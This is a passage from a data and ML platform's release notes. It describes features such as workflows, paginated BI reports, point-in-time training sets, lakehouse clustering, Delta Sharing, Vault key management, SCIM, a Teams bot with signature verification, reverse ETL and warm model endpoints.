  filled in, so a value containing `>` or `==` silently became part of the
  comparison. The split now happens on the expression as written, and respects
  quotes.
- **HTTP headers are rows, and a secret is picked by name** rather than typed
  as `{{secret:CI_TOKEN}}` from memory. Only names reach the browser; the value
  is resolved server-side at run time.
- **SQL models are ticked from the ones that exist**, not typed as a
  comma-separated list where a rename produced a step that built nothing and
  called it success. A model that has since been deleted stays in the list,
  ticked and flagged.
- **Every free-text field that takes a parameter has a Parameter button** that
  inserts `{{ params.name }}` at the cursor.
- **The step palette moved off the top of the canvas** and down the side, in
  four named groups. Fifteen buttons wrapped over three rows pushed the canvas
  down the screen and said nothing about which of them belonged together. Each
  family has its own colour, shared by the palette, the canvas and the run list.
- **The saved-workflow list is capped and searchable** instead of growing until
  it pushed the palette off the bottom of the card.

Five bugs found by testing this from the UI rather than from the tests: a step
that failed _inside_ its own start call was never retried (which was every HTTP
and SQL step); a graph containing any of the eleven new kinds saved and drew
fine and then failed at run against a `CHECK` that still listed four; picking a
workflow while another was loading left whichever response landed last in the
editor; a header row vanished if you chose its secret before typing its name;
and deleting workflows below the search threshold took the box away while
leaving its text still filtering. Each has a test that fails without its fix.

Two migrations (the orchestration tables, and the widened `CHECK`), 94 unit
tests. Knobs:
`WORKFLOW_STEP_TIMEOUT_MINUTES`, `WORKFLOW_RUNS_PER_SWEEP`,
`WORKFLOW_TRIGGER_PER_MIN`.

### Paginated reports in the BI Workspace

- **BI → Reports builds documents with pages, not a grid that scrolls.** A
  dashboard has no pages, so exporting one is a screenshot of a grid; a
  month-end pack, an invoice or a regulatory return needs the other shape. A
  report is a fixed page, a flow of blocks down it, and a **table that
  continues onto the next page with its header row redrawn** — the one thing a
  screenshot of a scrolling grid can never do. Page size (A4/Letter/Legal/A3),
  orientation, margin, and a running header and footer taking `{{page}}`,
  `{{pages}}`, `{{title}}`, `{{date}}` and `{{time}}`. The bands are stamped in
  a second pass, because the total page count is not knowable until the last
  block is placed and a footer that says "of 3" on a four-page report is worse
  than no footer.
- **A chart block is a dashboard widget.** The same query, the same cached
  rows, the same chart spec and the same renderer, so a number does not change
  when it moves from a tile to a page. **Add from a dashboard** puts one you
  already built onto a page — as the visual, or as the rows behind it — and
  carries the widget across by reference rather than rebuilding it, which is
  what makes the two surfaces incapable of disagreeing.
- **Generate the whole report with AI**, on the dashboard generator's own
  stack. The planner returns an ordered narrative of sections rather than a set
  of tiles, and says which belong in a table somebody will check a row of; each
  chosen section then runs the ordinary BI turn. A section that fails or
  returns no rows is reported with its reason and skipped, never faked.
- **The preview is the layout.** The designer and the PDF renderer call the
  same pagination function in the same units; a test builds real PDFs and
  asserts they agree on the page count for tables of 5, 60 and 200 rows.
- **Export is vector text**, not an image of a page — headings, paragraphs and
  table cells stay selectable; only charts are rasterised, from the very nodes
  the preview shows. Reports are owner-only. One migration.
- **Fixed: every BI generation traced as "Generic".** `llmJson` never sent the
  `stage` it was given, so the surface label on `execution_traces` was the
  fallback for the plan, SQL, chart, narrative and suggestion calls alike.

### Point-in-time training sets

- **A feature view can build a training set that cannot see the future.**
  Serving asks what an entity's features are now; training has to ask what
  they were when the label was true, and joining the latest feature row
  instead is the most expensive mistake in applied ML — the model learns from
  numbers that did not exist yet, scores beautifully, and fails in production.
  **Training set** on a view takes a table of labels, the column saying when
  each was true, and the label column matching each key column, then joins
  with an `ASOF LEFT JOIN` so every row keeps the features with the greatest
  feature timestamp at or before its own. Left, because a key whose features
  start later is still part of the training set. An optional **max feature
  age** refuses a stale join without dropping the row, and the view's
  timestamp is never joined in as a feature — a model that trains on the
  feature clock learns the shape of your ETL schedule. The build reports **how
  many rows would have differed** under the join written by hand: the leak, as
  a number, on your own data. A view with no timestamp column cannot build one
  and says so. No migration.

### Every service survives losing one instance

- **The stateless tiers now ship with two replicas, spread and budgeted.** The
  web tier already did. The analytics tier (which carries the scheduler), the
  Office renderer, the JS sandbox and the notebook gateway ran one replica, or
  two on possibly the same node, and none but the web tier had a
  `PodDisruptionBudget` — so a node drain or a cluster upgrade could take a
  whole tier at once. The analytics case was the quiet one: nothing serves
  traffic there, so scheduled refreshes, ETL schedules and view rebuilds just
  stopped. Running the sweep on both replicas is safe because each pass is
  claimed through the `cron_locks` lease with an atomic conditional update.
- **Compose services are health-checked, not just restarted.** A restart policy
  sees a process that exits; it cannot see one that is running and wedged,
  which is the failure an operator actually meets. The app, the lakehouse
  catalog, the Office renderer and the JS sandbox now each answer for
  themselves, using the client already in their image rather than a curl they
  do not ship. The catalog's window is long on purpose: an unclean stop makes
  Postgres replay its WAL before it accepts connections.
- **`docs/DEPLOYMENT.md` separates availability from durability** and gives a
  per-service table: what each service is, what breaks when it is lost, and
  what to do about it. It is explicit that one host is not highly available,
  and that three things need a decision you cannot delegate to a manifest —
  the lakehouse catalog and Supabase belong on managed Postgres, and
  single-node MinIO is not production object storage. The in-app self-hosting
  page carries the same guidance. No migration.

### A notebook's model reaches the registry

- **`run.save_model(...)` and `run.register(...)`.** A run could record an
  artifact's URI and digest, but producing that artifact was the author's
  problem: write a joblib file in the registry's contract, get it into the
  lake bucket without the bucket's credentials (a kernel holds none, on
  purpose), hash it, and only then call `finish`. Nobody did, so
  notebook-authored models stayed in notebooks. The kernel now sends the
  bytes to the platform, which writes them beside its own trainer's artifacts
  and records **the digest it computed from what arrived** — the value
  inference verifies before loading. `register` then turns the run into a
  model version by id or by name, creating the model when the name is new,
  through the same external-registration path: same contract, same audit
  rows, still a candidate until somebody promotes it. Both work from outside
  the platform with a user token. One upload is bounded by
  `ML_ARTIFACT_MAX_MB` (512 MB), editable under Admin → Developer runtime.
  One migration: `artifact_bytes` and the new setting.

### Clustering and a layout advisor

- **A lakehouse table's files can be rewritten in key order.** Partitioning
  decides which file a new row goes to; clustering decides the order of what
  is already there. **Layout** on a table's toolbar shows, from DuckLake's own
  per-file statistics, how many of the table's files a lookup on each column
  opens, beside which columns this week's queries filtered on, and advises —
  cluster by the filtered column whose files overlap, compact small files,
  rewrite again after new loads. **Rewrite now** ranges rows on the first key
  at row-count quantiles, one range per target-sized file, sorted by all keys,
  in one transaction that rolls back whole on failure; a filter on the key
  then opens only the matching files. **Keep clustered** hands the table to
  the hourly maintenance pass, which rewrites it when files land and leaves
  it out of file merging (merging would fold the ranges back together). Up to
  four keys; the target file size is per table, default
  `LAKEHOUSE_CLUSTER_FILE_BYTES` (128 MiB), never capped. One migration:
  `lakehouse_table_layouts`.

### Auto-ingest from object storage

- **A storage prefix can be watched for new files.** An object-storage
  source read its whole prefix every run, which is right for a file that is
  replaced and wrong for a landing zone, where every run re-read everything
  and an append target doubled it. **Only files not loaded before** on the
  source node lists the prefix and reads only what the engine has not
  loaded, keeping a small ledger on the cursor (the newest modification time
  loaded and the keys at that time) that is written only after the load
  committed. **Files per run** bounds a backlog. The source is drainable, so
  the pipeline can run continuous — and exactly-once into the lakehouse. A
  re-uploaded file loads again as a new version; an idle run hands downstream
  an empty frame of the right shape. Sandbox engine only; the Spark engine
  refuses it at save, by name. No migration.

### Exactly-once into the lakehouse

- **A continuous pipeline whose targets are all lakehouse tables cannot
  replay.** Positions were persisted after each tick's load, so a crash in
  the seconds between the commit and its report replayed one tick's batch —
  at-least-once, invisible only behind a merge target. Now each tick is one
  DuckLake transaction: every target's load and the tick's source positions
  (a hidden `_agentswarms.etl_cursors` table in the same catalog) commit
  together or not at all, and the next run resumes from the positions that
  committed with the rows, not from the report. The card says
  _exactly-once_ beside _continuous_ when a pipeline qualifies; one with a
  storage, database, HTTP or SaaS target stays at-least-once, since those
  have no part in the transaction. No migration.

### Delta Sharing: tables for people who are not users

- **Lakehouse tables can be shared outside the platform.** A grant shared a
  schema with an account; nothing reached an auditor, a partner or a
  customer's data team who had none. The lakehouse page's new **Shares**
  dialog bundles tables under a name, with an optional row filter and masked
  columns per table on top of the table's own policy, and mints a token per
  recipient — shown once as the profile file their client loads, revocable,
  optionally bound to an email and expiring. `/api/delta-sharing` serves the
  read side of the Delta Sharing 1.x protocol, which the `delta-sharing`
  Python package, Spark and other clients speak. What a recipient receives is a
  governed snapshot, never the lake's own Parquet: DuckLake keeps deleted rows
  in its data files, and a presigned URL bypasses every policy, so each read
  serves a SELECT through the same rewrite as any reader here, written by the
  engine to Parquet beside the lake with deletes applied, keyed by the table's
  file set and the policy so an unchanged table is written once. Files travel
  as presigned URLs signed for the endpoint recipients reach
  (`LAKEHOUSE_S3_PUBLIC_ENDPOINT`), valid for `SHARE_URL_EXPIRY_SECONDS`.
  Every read is audited under the token's label. One migration.

### Envelope encryption: the credential key can live in Vault

- **The key that encrypts every stored credential can come from a KMS.**
  It was `PROVIDER_CREDS_SECRET`, an environment variable: anyone who could
  read the process environment had it, nothing logged its use, and revoking
  it meant editing every host. `KMS_PROVIDER=vault` keeps the key-encrypting
  key in HashiCorp Vault Transit; a random data key is wrapped by it, stored
  in a new `encryption_keys` table, and unwrapped once per process start —
  the app holds a permission to decrypt, not the key, and Vault logs every
  unwrap. The stored ciphertext does not change, so the switch is a
  rotation: the env secret stays accepted for reading, everything new goes
  under the data key, and the existing re-encrypt sweep moves the rows. The
  default is unchanged — set nothing and it is `PROVIDER_CREDS_SECRET`,
  byte for byte. The settings card shows the provider, its probe, the data
  key's fingerprint, and the button that creates or rotates it (a key that
  does not unwrap to the same bytes is refused before it is stored).
  `/api/health/ready` reports whether the keyring loaded, and a process that
  cannot unwrap its data key refuses to start, naming the provider and key.
  Vault authenticates with a token, a mounted token file, or a Kubernetes
  service-account login. AWS KMS, GCP KMS, Azure Key Vault and OCI Vault are
  designed behind the same interface and refused by name until built. One
  migration.

### SCIM provisioning: joiners and leavers from the directory

- **The identity provider creates, deactivates and groups users.** SSO let
  people sign in; nothing created them before they did, deactivated them
  when they left, or kept groups in step, and the README said so under "No
  SCIM". `/api/scim/v2` is a SCIM 2.0 server now: Users and Groups with
  GET, POST, PUT, PATCH and DELETE, lookup filters (`userName eq`,
  `externalId eq`, `displayName eq`), paging, and the discovery endpoints
  an IdP reads first. A pushed user is created confirmed and passes the
  invite-only gate; `active: false` applies the same ban the IAM page does,
  so every session and key stops; a pushed group is an IAM group, so grants
  and model rules on it apply to whoever the IdP adds. PATCH is honoured in
  both dialects — Okta's path-less values and Entra's paths. The IdP
  authenticates with a token minted on the SSO tab's new **Provisioning
  (SCIM)** card, shown once and stored hashed, with when the IdP last used
  it. Two rules hold whatever the IdP sends: a superadmin can never be
  deactivated or deleted over SCIM (403, so a misconfigured push or a
  leaked token cannot take the last way in), and every write is an audit
  event under the token's label. Rate limited across tokens
  (`SCIM_RATE_LIMIT_PER_MIN`). One migration.

### Policies by tag

- **One security rule, applied wherever a tag is.** A policy named one
  table, so a `pii` column on ten tables meant ten policies and the
  eleventh shipped unmasked. Columns now carry tags in the Data Catalog's
  asset drawer (tables already did), both surviving re-crawls, and the
  lakehouse page's **Tag policies** button holds owner-wide rules: mask
  every column carrying a tag (blank or scramble), or filter every table
  carrying one. At read time the rules a table and its columns trigger are
  folded into the same per-table policy the parser-level rewrite enforces
  — masks union, filters AND, a blank beats a scramble — so nothing about
  enforcement changes and a table with no policy of its own still gets one
  from its tags. A filter rule is checked against every table carrying the
  tag when saved; the owner is never filtered; a Spark query on a
  tag-policed table is refused like one on a policed table. One migration.

### Column-level lineage

- **Pipelines and SQL models record which columns fed which.** Lineage
  was table-level: a run wrote one edge per (source, target) pair, a build
  one per model ref. A run now reports the columns every node's frame
  actually had, and the engine traces each target column back to the
  source columns it came from by what each transform does — renames,
  derives, aggregates, joins (pandas' `_x`/`_y` read as left and right),
  unions, selects — while a Python or SQL step is recorded as opaque, every
  output depending on every input, and the edge says so. A model's build
  traces each output column of its SELECT through DuckDB's own parse
  (aliases, functions, CTEs, subqueries, joins, `SELECT *`) to the lakehouse
  columns it reads, which joins a pipeline's column lineage to the model
  built on its target. The Data Catalog's asset drawer lists them under
  Column lineage, per column, upstream and downstream, opaque ones marked
  `≈`. The first live run found that the table-level rows omitted the new
  flag, a bulk insert sent null for it beside the column rows that had it,
  and every edge was refused — silently, because the insert's error was
  never read. Both writers set it explicitly now, and a refused lineage
  insert is logged with the pipeline's name. One migration (`exact` on
  `catalog_lineage`).

### Continuous pipelines: a stream drained by one long-running run

- **A pipeline can run continuously.** Kafka, Kinesis, Pub/Sub, webhook
  ingest and CDC were read in micro-batches on the scheduler's clock — one
  run per sixty-second sweep, each paying a sandbox start. Settings →
  Schedule → **Continuous** keeps one long-running run live: the same
  compiled program told to loop, draining the source every _poll every_
  seconds (straight away while a backlog lasts), persisting its positions
  after every committed load, and reporting rows and ticks the card shows
  live. The sweep starts a fresh run whenever none is live; a run ends on
  its own at the rollover (`ETL_CONTINUOUS_ROLLOVER_MINUTES`, default 12 h)
  and a run that fails outright is restarted after a backoff. Stop on the
  card cancels the live run. The save refuses a code pipeline or one without
  a drainable source, forces concurrency off, and chaining does not fire at
  a rollover. Verified live against the compose Redpanda from the page: a
  topic fed in bursts landed in a lakehouse table every three seconds, each
  message once. One migration.

### Distributed SQL: a lakehouse query on the Spark cluster

- **A `SELECT` can run on the Spark engine.** Every lakehouse and BI query
  ran on DuckDB inside one app worker — fast per core, spilling to disk, but
  one query never spanned machines, and the Spark engine served pipelines
  only. When a Spark endpoint or per-job provider is configured, the Query
  tab offers **Spark cluster** beside the lakehouse engine. The statement
  is governed exactly as on DuckDB; the catalog's inlined rows are flushed
  and a snapshot pinned; every table it reads is resolved to that
  snapshot's data and delete files; a sandbox builds one view per table on
  the cluster straight from those files (deletes applied by row position,
  the catalog's internal columns dropped), runs the statement in Spark SQL
  and posts the rows back to the same grid, badged `spark`. The cluster
  never opens a catalog session. Mounted schemas, tables under another
  owner's security policy, encrypted files and every write stay on DuckDB,
  and the page says why. A query holds its cluster for at most
  `LAKEHOUSE_SPARK_QUERY_MINUTES` (default 30); the History tab marks Spark
  answers. Verified live on the compose Spark 4.2 endpoint from the page: a
  table written, flushed, then edited returned the same rows and aggregates
  on Spark as on DuckDB, deleted rows absent. One migration.

### One graph from ingest to model

- **A pipeline's success can build SQL models and run ML schedules.**
  "Run after" chained a pipeline only to another pipeline; SQL models and ML
  schedules ran on their own clocks beside it. A pipeline now names, in
  Settings → "After it succeeds, also…", the models to build (every active
  one, or named ones with their ancestors) and the retrain / batch-predict
  schedules to run. Both run as the pipeline's owner, are recorded on their
  own pages with the trigger `chain`, and never rewrite the pipeline's
  outcome. The save path refuses a model or schedule that is not the
  owner's, by name. One migration.

### Resilience: a bounded catalog pool, incremental backups, an honest RPO

- **DuckDB extensions are baked into both images.** The first lakehouse
  request on a fresh container downloaded ~145 MB of extensions and took
  3.5 minutes before running a query — measured as a chained SQL-model
  build that took 214 s where the same build takes 7 s warm — and every
  restart, redeploy and new replica paid it again; offline it failed. The
  app image installs them at build time under the app user's home, the
  sandbox image under a read-only directory the generated lakehouse code
  prefers, so the engine's own INSTALL is instant and `.duckdb.org` is no
  longer needed on the sandbox egress allow-list.
- **The app image has a CA certificate bundle.** Found by the bake above:
  `node:22-slim` ships none, and nothing had noticed because Node carries
  its own root store, so every `fetch()` the app makes worked. DuckDB's
  httpfs is native OpenSSL and needs the system bundle — without it every
  HTTPS request from the lakehouse engine failed with "Problem with the
  SSL CA cert", which is every cloud bucket (S3, GCS, Azure) and every
  `read_csv('https://…')`. The local MinIO is plain HTTP, which is how it
  hid. Verified in the image: an HTTPS read failed before, works after.
- **The Docker socket proxy has a health check.** Seen live: its HAProxy
  wedged and every sandbox start failed with "Cannot reach the Docker
  socket-proxy" while `docker ps` said Up; the state now reads as unhealthy
  and the runbook names the one-line fix.
- **A busy Docker daemon no longer reads as stopped services.** Seen live
  the same day: a run failed with "Cannot reach the Docker socket-proxy …
  Start the runtime services" while they were running — the proxy's log
  showed `/_ping` taking 13 s because an image was being built on the same
  host, and discovery gave up at 2.5 s. The budget is 10 s
  (`DOCKER_PROXY_PING_TIMEOUT_MS`), and a proxy that accepts and stalls is
  reported as exactly that, with the fix for a stall.
- **The lakehouse catalog's connection budget is bounded.** The Postgres
  pool behind the DuckLake attachment held sessions per app worker with an
  acquire mode that ignored any limit. The engine now sets
  `LAKEHOUSE_CATALOG_CONNECTIONS` (default 8) and makes the pool wait rather
  than open more, so the catalog's `max_connections` has a sizing rule:
  the limit × workers × replicas, plus one per worker. Measured on the
  Compose catalog: 32 concurrent queries held 3 sessions unbounded, and
  stayed at the limit once set.
- **Backups copy only what is new.** `npm run backup -- --lake-mirror <dir>`
  keeps one standing mirror of the lake's Parquet and copies only objects it
  lacks; each backup still names the objects it needs, and the restore drill
  reads from the mirror. Measured live: the second run copied nothing.
- **A backup whose catalog points at missing files fails, and says which.**
  Every data file the catalog still references is looked for in the bucket
  after the dump.
- **The docs now state the recovery point and time** per deployment shape,
  what changes them, and that nothing replicates backups off the host.
- **The sandbox egress proxy runs two replicas** in the Kubernetes manifest,
  spread across nodes — it was every sandbox's only way out, and one replica.
- **The cloud runbooks provision highly-available catalogs** — Multi-AZ RDS,
  regional Cloud SQL, zone-redundant Azure — where they had provisioned
  single-instance ones on the production path.

### A Spark engine for pipelines

- **Opt-in per pipeline, the default untouched.** Settings → Engine chooses
  between the sandbox (pandas — what every pipeline was, byte-for-byte the
  same program) and a Spark cluster. Same graph, same canvas, same run log
  and metrics; what changes is where the program executes.
- **Spark Connect from the sandbox.** The run's sandbox holds only the
  pure-Python client — no JVM — and drives the cluster over gRPC, so every
  hardening decision made for the sandbox stands. Storage credentials travel
  as per-call options rather than on the cluster's shared configuration.
- **Native where it matters, shared where it doesn't.** Object-storage and
  JDBC reads and writes, every transform, quality gates and Delta (including
  MERGE) run on the cluster. CDC, stream drains, webhook ingest, spreadsheets,
  HTTP fetches, Custom Python, the lakehouse and HTTP/SaaS targets run in the
  sandbox and are lifted into Spark — each through the pandas compiler's own
  emitter, so the engines cannot disagree about what a node does.
- **Same answer on either engine.** pandas' semantics are reproduced on
  purpose where SQL's differ: null group keys, nulls sorting last, `_x`/`_y`
  join suffixes, a null failing a range check. Filter and derive expressions
  keep their pandas spelling and are translated to Spark SQL at save time;
  what Spark cannot express is refused at save, in words.
- **Refused at save, not on the cluster:** Iceberg targets, merge into plain
  files, merge into a database.
- **Two providers.** `static` points every run at one Spark Connect
  endpoint — locally, `docker compose --profile spark up -d` gives you a
  single-host Spark 4.2 server with the S3A, Delta and JDBC connectors on
  it. `k8s` creates **one cluster per run**: a driver pod that is also that
  run's Connect endpoint, plus the executors it asks for, sized in the admin
  form and deleted when the run ends — so a run's size is the node pool
  rather than one box, and nothing is paid for between runs.
- **A per-run cluster cannot outlive its run.** Executors are owned by the
  driver pod, so deleting it removes them; the driver carries a deadline the
  kubelet enforces even if the app never comes back; and every object is
  labelled with the run id, so the ETL sweep deletes clusters whose run is
  over even when nothing points at them. Provisioning takes minutes on a
  stock image, so the run stays queued while its cluster starts and the
  orphan reaper waits for it. `deploy/k8s/spark/spark-runtime.yaml` carries
  the namespace, service account, quota and network policy.

### A transformation layer over the lakehouse

- **SQL models.** A model is one `SELECT` that becomes a lakehouse table.
  `ref('other')` names another model, which both declares the dependency and
  resolves to its table, and a build walks the graph in dependency order — so
  a staging table is always rebuilt before the fact that reads it. The
  vocabulary is dbt's; the Jinja, macros, seeds and packages are deliberately
  absent, because the gap being closed is ordered transformation, not a
  templating language.
- **A failure stops where it happened.** When a model fails, or a test on it
  fails at `error` severity, everything downstream is **skipped** rather than
  rebuilt from data you already know is wrong. That is the whole reason to
  have a graph rather than a set of independent scheduled queries.
- **Tests** run against the table a model just wrote: `not_null`, `unique`,
  `accepted_values`, `range` and `row_count_min`, each at `error` (stop the
  downstream) or `warn` (record and carry on). A test that cannot run counts
  as an error, not a pass.
- **The two layers now point at each other.** A built model, and any lakehouse
  table, offers **Define metrics on this**, which opens the Semantic Layer
  editor on that table. The lakehouse is reached as a warehouse connection
  whose provider is the built-in lakehouse; that connection is not
  provisioned for anyone, so the editor offers to create it and asks only for
  a name. This always worked and nothing said so, which is why the two read as
  two features doing one job rather than two layers of one stack.
- **The Data & BI rail reads in the order data moves through it**: find it,
  move it, store it, shape it, define what it means, then use it. Eleven items
  in no particular order is a list you search rather than read. The docs rail
  follows the same order, and Integrations and Observability were tidied the
  same way.
- Models are built **as their owner**, into a schema that owner owns, with
  access re-checked at every build rather than trusted from when the model was
  saved. Every build audits what happened to each model; model-to-model
  lineage now appears in the Data Catalog beside crawled and ETL edges. Under
  **Data & BI → SQL Models**.

### Microsoft Teams as an agent channel

- **An agent or the analyst answers in Teams**, configured under
  **Integrations → Teams**: the bot's Microsoft App id, a client secret, and
  which agent answers. The turn runs as the bot's owner through the same shared
  path Slack uses — the same gateway body, IAM model rules, budgets, traces and
  audit rows. It is not a second way to run an agent.
- **Inbound requests are verified against Microsoft's published keys.** Slack
  signs with a shared secret, so verifying is an HMAC; Microsoft signs with a
  rotating RSA key, so this fetches the key set, picks the key the token names
  and checks an RS256 signature — never a key the token brought with it, which
  would verify the attacker's own signature. Then the issuer, the audience
  (this bot's App id, so another bot's valid Microsoft token is still refused)
  and **the service URL**: the token says where the bot may reply, and without
  that check an attacker can make it post the answer, and whatever it read, to
  a host they control. `alg` is pinned to RS256 rather than read from the
  token, and every check fails closed.
- **A single-tenant registration answers its own tenant only.** The token
  proves Microsoft sent the request; it does not prove which organisation it
  came from.
- **It never answers itself.** Teams delivers a bot its own posts, and a bot
  that answers itself never stops. Reactions, typing and `conversationUpdate`
  are acknowledged and ignored — none of them is a question — and the mention
  markup is taken out so the agent is not asked to interpret its own name as
  part of the question.
- **The client secret is not optional, and the page says so.** A Slack slash
  command carries a reply URL that needs no credential; the Bot Framework never
  sends one, so every answer is posted with a token minted from the secret. A
  bot without one receives questions and cannot answer them. The secret is
  written and never read back, an edit that does not mention it keeps the
  stored one, and a 401 from Teams drops the cached token so a rotated secret
  recovers on the next turn rather than repeating a stale one.
- Teams stops waiting after about fifteen seconds and a turn takes 30–95, so
  the endpoint acknowledges immediately and posts the answer to the
  conversation when it is ready.
- `channelTargetMissing` now names the right settings page per channel — it is
  the message someone reads when the bot cannot answer, and sending a Teams
  user to the Slack page was the whole failure.

### Reverse ETL into HubSpot and Salesforce

- **A named target, because a 200 is not a success here.** HubSpot and
  Salesforce answer `200` and report per-record failures inside the body. The
  generic HTTP target checks the status code, sees 200, and records every row
  as loaded — so a run that pushed 5,000 contacts and had 4,000 rejected for a
  missing required property shows in the run history as a complete success, and
  nobody finds out until somebody asks the CRM why the numbers are wrong. The
  new **SaaS tool** target reads HubSpot's `numErrors`/`errors` and
  Salesforce's per-record `success` flag and **fails the run**, naming what was
  rejected. A Salesforce reply that is not a per-record list at all counts as
  every record failing, because "the shape was wrong so nothing was checked"
  must never read as success.
- **It writes through a connection you already have.** The same HubSpot or
  Salesforce connection that syncs contacts in pushes them back out, so there
  is no second copy of the CRM credential to manage. Pick the object and the
  column that identifies a record — a HubSpot unique property, a Salesforce
  External ID field — and every other column is sent as a field. It is an
  upsert, so the same row twice updates rather than duplicates.
- **Two vendor rules it applies for you.** The batch cap (100 for HubSpot, 200
  for Salesforce) is enforced here, because exceeding it rejects the whole
  batch rather than one record and nobody should have to look that number up.
  And the id column is checked against the frame before the first request,
  because otherwise every record is rejected one batch at a time.
- **Read-only stays read-only.** Only HubSpot and Salesforce can be written to;
  Stripe, Shopify, Jira, Zendesk and Google Sheets remain sources. Creating a
  charge or an issue from a nightly pipeline is a different kind of decision,
  and this is not the door for it.
- **A shared connection can be read from but not written to.** An IAM share
  grants pulling rows out; pushing records into somebody else's CRM is a bigger
  step and should be its own grant. Reverse-ETL targets resolve owner-only, and
  the stored credential is decrypted server-side, injected into the sandbox's
  environment and added to the run's scrub list.
- A run blocked by the egress proxy now **names the host** it could not reach
  instead of leaving a bare 403 to be correlated with a proxy people forget is
  there.

### Training searches across several sandboxes

- **A job is no longer one container.** A training job tries several
  algorithms and then tunes the best of them, and it did all of that in one
  sandbox, one candidate after another. Set **Search workers** under
  **Admin → Developer runtime** (or `ML_TRAIN_WORKERS`) above 1 and the search
  is dealt out: worker _w_ of _n_ takes candidates _w_, _w+n_, _w+2n_…, and the
  job keeps whichever worker's model scored best.
- **A single model still trains in one container**, and the docs say so in
  those words. Splitting one fit across machines needs a distributed framework
  and a cluster; a model that does not fit in one sandbox's memory still does
  not fit. What this buys is wall-clock on the search, which is where the
  wizard's time actually goes. Claiming more would be a lie the user discovers
  at the worst moment.
- **Three limits bound it and the job takes the smallest.** Only
  classification and regression enumerate their candidates up front —
  clustering picks its `k` from the row count and forecasting its methods from
  the shape of the series, both inside the sandbox, so the server cannot deal
  out their candidates and those tasks still run in one container. Never more
  workers than candidates. And never more than the runtime lets one person
  hold, which is the limit that actually bites: sessions-per-user counts their
  open notebooks too, so a job takes fewer workers rather than failing to start
  the extras.
- **Candidates are dealt round-robin, not in blocks.** The list is ordered
  cheapest-first, so blocks would hand worker 0 every fast model and the last
  worker every slow one — and a job takes as long as its slowest worker.
- **A worker that dies does not lose the job.** Three of four finishing still
  produces a model: the leaderboard is merged from everyone who reported, each
  row keeps the worker that ran it (so "why is there no lightgbm row" has an
  answer), and the version's warnings say how many workers never came back and
  what the failed ones said. Only an all-workers-failed search fails.
- **Exactly one worker finalises the job.** The count of finished workers is
  kept by a database function that appends and counts in a single statement,
  so of _n_ simultaneous callbacks precisely one sees itself as last. A
  repeated callback for a worker already recorded matches nothing and does
  nothing. Cancelling stops every sandbox, and the orphan sweep polls every
  worker's session rather than the first — with _n_ workers there are _n_
  callbacks that can be lost.
- **Ties break on the lowest worker number**, so re-running the same job on the
  same data picks the same model. A winner that depended on which container
  answered first would not be reproducible, and reproducibility is most of what
  the registry is for.
- The version is written by **one** function whichever way the job trained, so
  a distributed run cannot record itself differently from a single-container
  one. A job with one worker is byte-identical to what it was: no shard in the
  stash, no candidate list in the bundle, the same artifact path.

### Experiments — the twenty runs behind the one version

- **What was tried is now recorded, not just what shipped.** The registry
  keeps every version with its metrics. What nothing kept was the work before
  that: the runs in a notebook that led to the one worth keeping, which lived
  in output cells until somebody re-ran it. Then "why is this the learning
  rate" had no answer a month later, and a colleague could not see that the
  obvious idea had been tried and had not worked.
- **An experiment is a named question; a run is one attempt at it.** Anything
  that can reach the platform can log one — a notebook with its session token,
  a script with a user token — through `/api/ml/experiments`. In a notebook
  the client is already injected: `with agentswarms.start_run("churn-v2",
params={"lr": 0.01}) as run:`, then `run.log_metric("loss", loss,
step=epoch)`.
- **It fails in the right direction.** `start_run` raises if it cannot start,
  because a run you believe is recording and is not is worse than one that
  never began. Every later call warns and continues: losing an epoch's metrics
  is not worth losing the epoch, and a logging call that raises three hours
  into unattended training is the wrong trade. As a context manager it closes
  the run whichever way the cell ends, recording the traceback as the failure.
- **The curve survives and the score stays single.** `log_metric(k, v,
step=n)` keeps the point as `k@n` and updates the bare `k` to the latest
  value, so a training loop's history is there without giving up one answer to
  "what did this run score". The panel draws those points as a sparkline, and
  marks which parameters actually **differed** between the runs shown — in a
  list of twenty the constants are noise and the one that moved is the
  experiment.
- **A run can become a version.** One that recorded both `artifact_uri` and
  `artifact_sha256` is registered from its row through the same path an
  external registration takes: same digest check before inference loads it,
  same audit trail, same contract. Both fields, because a version whose
  artifact nobody can verify is not a version. It arrives as a **candidate** —
  promoting it is a separate, deliberate step, since that is the seam between
  trying things and shipping one.
- **Runs are data, not configuration.** Creating an experiment writes an audit
  row; a metric does not, or a loop logging per epoch would write more audit
  rows than the audit log is for. The promotion is audited as
  `ml.experiment.promote`, because that is the moment something becomes
  servable. Both tables are owner-only under RLS and every write re-checks the
  caller's id: a run id is a uuid, not a capability. A finished run refuses
  later writes, so a straggler cannot rewrite the record.
- Under **ML Models → Experiments**. Nothing is created there: the first
  `start_run()` call creates its own experiment.

### Feature views — score by key, not by row

- **The caller stops computing features.** A model trained on a table whose
  columns were built by SQL was scored by POSTing those same column names with
  values the caller worked out itself, in its own code, months later. Nothing
  checked that its arithmetic matched the training set's, so the model got
  numbers of the right shape and the wrong meaning and answered confidently.
  A **feature view** names a table, the column(s) that identify a row and
  which columns are features; `/api/ml/predict` then accepts
  `{"keys": [{"customer_id": "c-1"}]}` and reads the values from the same
  table training read.
- **It materialises nothing.** The table is whatever built it, and a
  SQL model is the natural author: its name is its table, its schedule
  keeps it fresh, its `unique` test can assert the key and its lineage is
  already recorded.
- **It does not guess.** Rows are matched back to keys by key rather than by
  result order, a key that matches nothing is named in `keys_not_found` rather
  than filled with nulls, and a key matching two rows is refused unless the
  view says which column decides the latest. A column list is always sent
  explicitly, so a column added to the table later cannot silently become a
  feature the model never trained on.
- Nothing changes for a model without a view: callers keep sending whole rows.
  Under **ML Models → Feature views**, attached on the model page.

### Warm inference endpoints

- **A model version can be held in memory instead of started per call.** Every
  prediction used to start a container, boot Python, import the ML stack,
  download and digest-check the artifact, score, post back and exit. A
  **deployment** pays that once. Measured end to end on one row: **1.3 s warm
  against 27 s cold**, of which the scoring itself is **45 ms either way** —
  that is the model, and it does not change. What is left is the platform's
  own book-keeping, which on a laptop talking to a remote database is almost
  entirely round trips.
- **The scoring is not a second implementation.** The sandbox loads the same
  program the batch path runs and calls the same `_predict`, so a warm answer
  and a cold answer come from the same fitted pipeline and the same
  digest-verified artifact. Verified live: identical class and identical
  per-class probabilities to the last digit.
- **It pins a version.** Promoting a new one marks the endpoint stale and
  leaves it serving what it was serving, and it refuses to answer for a
  version it is not holding. If the endpoint is down, loading, or on another
  version, the prediction falls back to the sandbox — slower, never wrong.
  Every reply says which path served it.
- Recorded and audited exactly like a cold prediction. Off by default, stopped
  when idle unless **Keep warm** is on, and capped per user and per instance,
  because a held-open scorer costs memory whether or not anyone is scoring.
  Under **Automation → Warm endpoint** on the model page.

### The AI gateway keeps growing

